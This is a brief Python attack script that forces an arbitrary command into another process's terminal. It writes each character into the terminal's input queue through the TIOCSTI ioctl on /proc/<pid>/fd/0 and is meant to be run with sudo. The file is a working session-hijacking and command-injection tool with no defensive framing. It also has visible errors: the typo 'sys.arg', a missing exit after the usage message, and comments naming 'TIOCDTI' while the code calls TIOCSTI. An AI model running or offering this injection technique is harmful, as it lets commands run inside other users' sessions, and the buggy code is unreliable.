#!/usr/bin/env python3
import fcntl
import termios
import os
import sys

def inject_with_tiocdti(tty_path, command):
    """Inject command using TIOCDTI ioctl"""
    # Open the TTY device
    fd = os.open(tty_path, os.O_RDWR)
    try:
        # Send each character using TIOCDTI
        for char in command + '\n' + '\r':
            # TIOCDTI ioctl call
            # Note: TIOCDTI value might vary by system
            fcntl.ioctl(fd, termios.TIOCSTI, char.encode())
    except Exception as e:
        print(f"TIOCDTI failed: {e}")
    finally:
        os.close(fd)

if __name__ == "__main__":
    if len(sys.argv) != 3:
        print(f"Usage:sudo python3 {sys.arg[0]} <pid> <command>")

    inject_with_tiocdti(f"/proc/{sys.argv[1]}/fd/0", sys.argv[2])

